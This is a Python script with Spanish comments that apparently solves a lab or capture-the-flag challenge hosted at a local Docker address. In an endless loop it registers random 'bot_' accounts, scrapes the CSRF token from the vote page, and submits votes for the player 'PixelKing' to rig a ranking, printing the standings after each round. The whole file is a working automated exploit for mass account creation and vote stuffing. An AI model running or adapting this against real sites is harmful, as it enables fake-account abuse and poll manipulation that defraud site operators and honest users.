import requests
from bs4 import BeautifulSoup
import time
import random
import string
import sys

# Configuración de URLs
BASE_URL = "http://172.17.0.2"
SIGNUP_URL = f"{BASE_URL}/signup.php"
VOTE_URL = f"{BASE_URL}/vote.php"
INDEX_URL = f"{BASE_URL}/index.php"

# Configuración del objetivo
TARGET = "PixelKing"
VOTE_PARAM = "fde59735d" 

def generar_string(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))

def mostrar_estado_ranking():
    try:
        r = requests.get(INDEX_URL, timeout=5)
        soup = BeautifulSoup(r.text, 'html.parser')
        filas = soup.find_all('tr')
        
        print("\n" + "="*45)
        print(f" {'[ RANKING ACTUAL ]':^43}")
        print("="*45)
        print(f"{'JUGADOR':<20} | {'VOTOS':<10}")
        print("-" * 45)
        
        for fila in filas:
            celdas = fila.find_all('td')
            if len(celdas) >= 4:
                nombre = celdas[1].get_text(strip=True)
                votos = celdas[3].get_text(strip=True)
                marcador = " ⭐" if TARGET in nombre else ""
                print(f"{nombre:<20} | {votos:<10} {marcador}")
        print("="*45 + "\n")
    except Exception as e:
        print(f"[-] Error al consultar ranking: {e}")

def ejecutar_ataque_completo():
    s = requests.Session()
    s.headers.update({'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:140.0)'})
    
    user = "bot_" + generar_string(6)
    password = "pass_" + generar_string(6)

    try:
        # 1. Registro
        s.post(SIGNUP_URL, data={'username': user, 'password': password}, allow_redirects=True)
        
        # 2. Captura de CSRF
        res_voto_page = s.get(VOTE_URL)
        soup = BeautifulSoup(res_voto_page.text, 'html.parser')
        csrf_input = soup.find('input', {'name': '_csrf'})
        
        if not csrf_input:
            return False, "Token no encontrado"
            
        token = csrf_input['value']

        # 3. Envío del voto
        payload_voto = {'_csrf': token, VOTE_PARAM: TARGET}
        res_final = s.post(VOTE_URL, data=payload_voto, headers={'Referer': VOTE_URL})
        
        if "Voto registrado" in res_final.text:
            return True, user
        return False, "Voto no confirmado"

    except Exception as e:
        return False, str(e)

if __name__ == "__main__":
    print("🚀 Iniciando bucle infinito de inyección...")
    print("⚠️  Presiona CONTROL + C para detener el script.\n")
    
    contador_total = 0
    
    try:
        while True:
            exito, info = ejecutar_ataque_completo()
            
            if exito:
                contador_total += 1
                print(f"[+] [{time.strftime('%H:%M:%S')}] Voto exitoso con usuario: {info}")
            else:
                print(f"[-] [{time.strftime('%H:%M:%S')}] Fallo: {info}")

            # Mostrar el ranking actualizado después de la acción
            mostrar_estado_ranking()
            
            print(f"[*] Total inyectados en esta sesión: {contador_total}")
            print(f"[*] Esperando 10 segundos para el próximo ciclo...\n")
            
            # Pausa de 10 segundos
            time.sleep(10)
            
    except KeyboardInterrupt:
        print("\n\n[!] Deteniendo el exploit...")
        print(f"[#] Resumen: Se inyectaron {contador_total} votos exitosamente.")
        print("[*] ¡Buen trabajo, informático! Saliendo...")
        sys.exit(0)
